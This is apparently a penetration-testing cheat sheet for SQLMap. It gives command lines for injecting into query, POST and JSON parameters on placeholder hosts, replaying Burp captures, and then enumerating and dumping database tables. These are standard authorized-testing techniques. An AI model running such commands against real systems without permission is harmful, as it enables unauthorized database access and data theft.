---
title: SQLMap
description: >-
  SQL injection workflows for captured requests, targeted detection, schema inspection, and reproducible SQLMap sessions.
icon: wand-magic-sparkles
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# SQLMap

## SQLMap — Cheat Sheet

{% hint style="info" %}
**What is SQLMap?**

SQLMap automates SQL injection detection and database interaction. Its results depend on the exact request, injectable parameter, database engine, and response comparison; preserve these inputs when reproducing a finding.
{% endhint %}

<details open>

<summary>Request Setup</summary>

{% code title="Inspect advanced options" overflow="wrap" %}
```bash
sqlmap -hh
```
{% endcode %}

{% code title="Target one query parameter" overflow="wrap" %}
```bash
sqlmap -u 'https://app.example.test/catalog?item=17' -p item --batch
```
{% endcode %}

Export the raw request from Burp and retain its method, headers, and body.

{% code title="Use a captured HTTP request" overflow="wrap" %}
```bash
sqlmap -r requests/catalog.txt -p item --batch
```
{% endcode %}

{% code title="Test a POST parameter" overflow="wrap" %}
```bash
sqlmap -u 'https://app.example.test/search' --data='term=notebook&sort=name' -p term
```
{% endcode %}

{% code title="Mark a JSON insertion point" overflow="wrap" %}
```bash
sqlmap -u 'https://api.example.test/search' --data='{"query":"notebook*"}' -H 'Content-Type: application/json'
```
{% endcode %}

{% code title="Replay through Burp" overflow="wrap" %}
```bash
sqlmap -r requests/catalog.txt --proxy='http://127.0.0.1:8080'
```
{% endcode %}

</details>

<details open>

<summary>Detection and Response Comparison</summary>

Technique values are letter codes: B, E, U, S, T, and Q; UNION is U.

{% code title="Restrict to boolean and UNION techniques" overflow="wrap" %}
```bash
sqlmap -r requests/catalog.txt -p item --technique=BU
```
{% endcode %}

{% code title="Match a stable true-response marker" overflow="wrap" %}
```bash
sqlmap -r requests/catalog.txt -p item --technique=B --string='Item available'
```
{% endcode %}

{% code title="Use text-only response comparison" overflow="wrap" %}
```bash
sqlmap -r requests/catalog.txt -p item --text-only
```
{% endcode %}

{% code title="Set a known database engine" overflow="wrap" %}
```bash
sqlmap -r requests/catalog.txt --dbms=PostgreSQL
```
{% endcode %}

{% code title="Refresh an anti-CSRF field" overflow="wrap" %}
```bash
sqlmap -r requests/catalog.txt --csrf-token=csrf --csrf-url='https://app.example.test/search'
```
{% endcode %}

{% code title="Throttle and log requests" overflow="wrap" %}
```bash
sqlmap -r requests/catalog.txt --delay=0.5 --timeout=20 -t evidence/sqlmap-http.txt
```
{% endcode %}

</details>

<details open>

<summary>Database Inspection</summary>

{% code title="Identify database context" overflow="wrap" %}
```bash
sqlmap -r requests/catalog.txt --banner --current-user --current-db
```
{% endcode %}

{% code title="Enumerate application tables" overflow="wrap" %}
```bash
sqlmap -r requests/catalog.txt -D inventory --tables
```
{% endcode %}

{% code title="Inspect a selected table" overflow="wrap" %}
```bash
sqlmap -r requests/catalog.txt -D inventory -T products --columns
```
{% endcode %}

{% code title="Retrieve a bounded sample" overflow="wrap" %}
```bash
sqlmap -r requests/catalog.txt -D inventory -T products -C id,name --dump --start=1 --stop=5
```
{% endcode %}

{% code title="Run a read-only SQL query" overflow="wrap" %}
```bash
sqlmap -r requests/catalog.txt --sql-query='SELECT CURRENT_TIMESTAMP'
```
{% endcode %}

{% code title="Keep output in one directory" overflow="wrap" %}
```bash
sqlmap -r requests/catalog.txt --output-dir=./evidence/sqlmap --batch
```
{% endcode %}

</details>
